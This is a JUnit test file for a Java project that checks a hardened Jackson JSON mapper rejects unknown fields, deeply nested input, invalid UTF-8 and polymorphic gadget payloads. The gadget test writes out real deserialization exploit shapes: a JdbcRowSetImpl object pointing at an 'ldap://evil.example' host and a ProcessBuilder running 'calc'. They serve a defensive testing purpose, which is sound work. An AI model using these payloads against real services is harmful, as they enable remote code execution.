package com.minduel;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertThrows;
import static org.junit.jupiter.api.Assertions.assertTrue;

import com.fasterxml.jackson.databind.ObjectMapper;
import com.fasterxml.jackson.databind.exc.MismatchedInputException;
import com.fasterxml.jackson.databind.exc.UnrecognizedPropertyException;
import com.minduel.common.json.StrictObjectMapperConfig;
import java.io.ByteArrayInputStream;
import java.nio.charset.StandardCharsets;
import java.time.Instant;
import java.util.Map;
import org.junit.jupiter.api.Test;

class StrictObjectMapperConfigTest {

    private final ObjectMapper mapper = StrictObjectMapperConfig.commandObjectMapper();

    @Test
    void rejectsUnknownFieldsForCommands() {
        String json = "{\"value\":1,\"extra\":true}";
        assertThrows(
                UnrecognizedPropertyException.class,
                () -> mapper.readValue(json, SimpleCommand.class));
    }

    @Test
    void rejectsDepthBombBeyondMaxNesting() {
        assertEquals(20, StrictObjectMapperConfig.MAX_NESTING_DEPTH);
        // Nesting depth > 20 is a JSON depth bomb.
        String deep = "[".repeat(25) + "1" + "]".repeat(25);
        assertThrows(Exception.class, () -> mapper.readTree(deep));

        String deepObject = "{\"a\":".repeat(25) + "1" + "}".repeat(25);
        assertThrows(Exception.class, () -> mapper.readTree(deepObject));
    }

    @Test
    void rejectsPolymorphicGadgetPayloadsWithoutDefaultTyping() {
        // Classic polymorphic gadget shape (@class / @type) must not deserialize into a command.
        String gadget =
                "{\n"
                        + "  \"@class\": \"com.sun.rowset.JdbcRowSetImpl\",\n"
                        + "  \"dataSourceName\": \"ldap://evil.example/obj\",\n"
                        + "  \"autoCommit\": true\n"
                        + "}";
        assertThrows(Exception.class, () -> mapper.readValue(gadget, SimpleCommand.class));

        String typed =
                "[\n"
                        + "  \"java.util.HashMap\",\n"
                        + "  {\n"
                        + "    \"@class\": \"java.lang.ProcessBuilder\",\n"
                        + "    \"command\": [\"calc\"]\n"
                        + "  }\n"
                        + "]";
        assertThrows(Exception.class, () -> mapper.readValue(typed, Object.class));
        assertThrows(Exception.class, () -> mapper.readValue(typed, Map.class));

        // Default typing remains deactivated — plain commands still require known properties only.
        assertThrows(
                MismatchedInputException.class,
                () -> mapper.readValue("\"not-an-object\"", SimpleCommand.class));
    }

    @Test
    void rejectsInvalidUtf8() {
        // Overlong / invalid UTF-8 byte sequences must not parse as a command body.
        byte[] invalidUtf8 = new byte[] {(byte) 0xC3, (byte) 0x28}; // invalid continuation
        assertThrows(
                Exception.class,
                () -> mapper.readValue(new ByteArrayInputStream(invalidUtf8), SimpleCommand.class));

        byte[] orphanContinuation = new byte[] {(byte) 0x80, (byte) 0x61};
        assertThrows(
                Exception.class,
                () -> mapper.readValue(new ByteArrayInputStream(orphanContinuation), SimpleCommand.class));

        // Valid UTF-8 still works.
        byte[] valid = "{\"value\":2}".getBytes(StandardCharsets.UTF_8);
        try {
            SimpleCommand cmd = mapper.readValue(valid, SimpleCommand.class);
            assertEquals(2, cmd.value());
        } catch (Exception ex) {
            throw new AssertionError("valid UTF-8 must parse", ex);
        }
    }

    @Test
    void supportsJavaTimeWithoutTimestampsByDefault() throws Exception {
        Instant instant = Instant.parse("2026-07-18T12:00:00Z");
        String json = mapper.writeValueAsString(new TimedCommand(instant));
        assertTrue(json.contains("2026-07-18T12:00:00Z"));
        TimedCommand roundTrip = mapper.readValue(json, TimedCommand.class);
        assertEquals(instant, roundTrip.when());
    }

    @Test
    void documentsUtf8AndBounds() {
        assertEquals(StandardCharsets.UTF_8.name(), "UTF-8");
        assertTrue(StrictObjectMapperConfig.MAX_STRING_LENGTH > 0);
        assertTrue(StrictObjectMapperConfig.MAX_NUMBER_LENGTH > 0);
    }

    public record SimpleCommand(int value) {}

    public record TimedCommand(Instant when) {}
}
